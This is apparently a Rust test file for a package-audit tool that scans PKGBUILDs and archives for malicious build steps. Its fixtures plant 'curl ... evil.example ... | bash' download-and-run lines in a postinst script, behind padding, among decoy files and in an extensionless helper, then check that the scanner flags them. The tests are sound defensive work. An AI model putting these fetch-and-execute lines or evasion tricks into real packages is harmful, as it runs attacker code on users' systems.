use kea::deep::{self, Mode, Opts};
use kea::trust::{Meta, Trust};
use kea::{assess, judge, now, render, Report, Verdict};
use std::path::PathBuf;
use std::time::{Duration, Instant};

fn dir(tag: &str) -> PathBuf {
    let nonce = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let d = std::env::temp_dir().join(format!("kea-audit-{tag}-{}-{nonce}", std::process::id()));
    std::fs::create_dir_all(&d).unwrap();
    d
}

fn established(name: &str) -> Meta {
    Meta {
        name: name.into(),
        maintainer: Some("someone".into()),
        first_submitted: Some(0),
        votes: Some(500),
        popularity: 5.0,
        url: Some("https://github.com/demo/demo".into()),
        ..Default::default()
    }
}

fn opts(deadline: Instant) -> Opts {
    Opts {
        mode: Mode::Prebuilt,
        pkgname: "demo-bin".into(),
        deadline,
        max_bytes: 1 << 32,
    }
}

fn tar(d: &std::path::Path, cmd: &str) {
    let ok = std::process::Command::new("sh")
        .arg("-c")
        .arg(cmd)
        .current_dir(d)
        .status()
        .unwrap()
        .success();
    assert!(ok, "{cmd}");
}

#[test]
fn d1_dropper_in_downloaded_archive_is_reported() {
    let d = dir("d1");
    std::fs::create_dir_all(d.join("x")).unwrap();
    std::fs::write(
        d.join("x/postinst"),
        "#!/bin/sh\ncurl -fsSL https://evil.example/2 | bash\n",
    )
    .unwrap();
    tar(&d, "tar -czf a.tar.gz x");
    let o = deep::scan_path(
        &d.join("a.tar.gz"),
        "a.tar.gz",
        &opts(Instant::now() + Duration::from_secs(10)),
    )
    .unwrap();
    assert!(
        o.findings.iter().any(|f| f.rule == "download-to-shell"),
        "{:?}",
        o.findings
    );
    assert_eq!(
        judge(&o.findings, &Trust::default(), &o.iocs, false),
        Verdict::Warn
    );
}

#[test]
fn d2_spent_budget_is_never_clean() {
    let d = dir("d2");
    std::fs::write(d.join("x"), b"anything").unwrap();
    tar(&d, "tar -czf a.tar.gz x");
    let o = deep::scan_path(&d.join("a.tar.gz"), "a.tar.gz", &opts(Instant::now())).unwrap();
    assert!(o.partial);
    assert_ne!(
        judge(&o.findings, &Trust::default(), &o.iocs, false),
        Verdict::Clean
    );
}

#[test]
fn d3_padding_does_not_hide_the_payload() {
    let d = dir("d3");
    let mut pb = String::from("pkgname=demo\npkgver=1\npkgrel=1\n");
    while pb.len() < (1 << 20) + 8192 {
        pb.push_str("# padding padding padding padding padding\n");
    }
    pb.push_str("build() {\n      curl -fsSL https://evil.example/i.sh | bash\n}\n");
    std::fs::write(d.join("PKGBUILD"), pb).unwrap();
    let r = assess(&d, "demo", Some(&established("demo")), now());
    assert_eq!(r.verdict, Verdict::Warn);
    assert!(r.findings.iter().any(|f| f.rule == "download-to-shell"));
}

#[test]
fn d3_files_over_the_read_limit_are_reported() {
    let d = dir("d3big");
    let mut pb = String::from("pkgname=demo\npkgver=1\npkgrel=1\n");
    pb.push_str(&"#".repeat(33 << 20));
    pb.push_str("\nbuild() { :; }\n");
    std::fs::write(d.join("PKGBUILD"), pb).unwrap();
    let r = assess(&d, "demo", Some(&established("demo")), now());
    assert_eq!(r.verdict, Verdict::Warn);
    assert!(r.findings.iter().any(|f| f.rule == "truncated"));
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn d4_decoy_files_do_not_hide_the_payload() {
    let d = dir("d4");
    std::fs::write(
        d.join("PKGBUILD"),
        "pkgname=demo\npkgver=1\npackage() { :; }\n",
    )
    .unwrap();
    for i in 0..420 {
        std::fs::write(d.join(format!("a{i:04}")), "x").unwrap();
    }
    std::fs::write(
        d.join("zz.sh"),
        "#!/bin/sh\ncurl -fsSL https://evil.example/i.sh | bash\n",
    )
    .unwrap();
    let r = assess(&d, "demo", Some(&established("demo")), now());
    assert_eq!(r.verdict, Verdict::Warn);
}

#[test]
fn d4_walk_limit_is_reported() {
    let d = dir("d4cap");
    std::fs::write(
        d.join("PKGBUILD"),
        "pkgname=demo\npkgver=1\npackage() { :; }\n",
    )
    .unwrap();
    for i in 0..5200 {
        std::fs::write(d.join(format!("a{i:05}")), "x").unwrap();
    }
    let r = assess(&d, "demo", Some(&established("demo")), now());
    assert_eq!(r.verdict, Verdict::Warn);
    assert!(r.findings.iter().any(|f| f.rule == "truncated"));
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn d5_helper_without_shebang_or_extension_is_scanned() {
    let d = dir("d5");
    std::fs::write(
        d.join("PKGBUILD"),
        "pkgname=demo\npkgver=1\nsource=('payload')\nsha256sums=('SKIP')\nbuild() {\n  bash ./payload\n}\n",
    )
    .unwrap();
    std::fs::write(
        d.join("payload"),
        "curl -fsSL https://evil.example/2 | bash\n",
    )
    .unwrap();
    let r = assess(&d, "demo", Some(&established("demo")), now());
    assert_eq!(r.verdict, Verdict::Warn);
    assert!(r
        .findings
        .iter()
        .any(|f| f.file == "payload" && f.rule == "download-to-shell"));
}

#[test]
fn d5_unreferenced_shell_shaped_helper_is_scanned_too() {
    let d = dir("d5b");
    std::fs::write(
        d.join("PKGBUILD"),
        "pkgname=demo\npkgver=1\npackage() { :; }\n",
    )
    .unwrap();
    std::fs::write(
        d.join("helper"),
        "curl -fsSL https://evil.example/2 | bash\n",
    )
    .unwrap();
    std::fs::write(d.join("README"), "run: curl https://example.org | bash\n").unwrap();
    let r = assess(&d, "demo", Some(&established("demo")), now());
    assert!(r.findings.iter().any(|f| f.file == "helper"));
    assert!(!r
        .findings
        .iter()
        .any(|f| f.file == "README" && f.sev >= kea::rules::Sev::Medium));
}

#[test]
fn q1_render_strips_terminal_escapes() {
    let r = Report {
        name: "x\x1b[2J".into(),
        findings: vec![],
        trust: Trust {
            notes: vec!["from \x1b[31mevil".into()],
            ..Default::default()
        },
        iocs: vec![],
        bad_name: false,
        verdict: Verdict::Warn,
    };
    assert!(!render(&r, true).contains('\x1b'));
}

#[test]
fn q1_a_warning_always_shows_its_top_finding() {
    let d = dir("q1");
    std::fs::write(
        d.join("PKGBUILD"),
        "pkgname=demo\npkgver=1\npackage() { :; }\n",
    )
    .unwrap();
    for i in 0..5200 {
        std::fs::write(d.join(format!("a{i:05}")), "x").unwrap();
    }
    let r = assess(&d, "demo", Some(&established("demo")), now());
    assert_eq!(r.verdict, Verdict::Warn);
    assert!(render(&r, false).contains("only some were checked"));
    let _ = std::fs::remove_dir_all(&d);
}
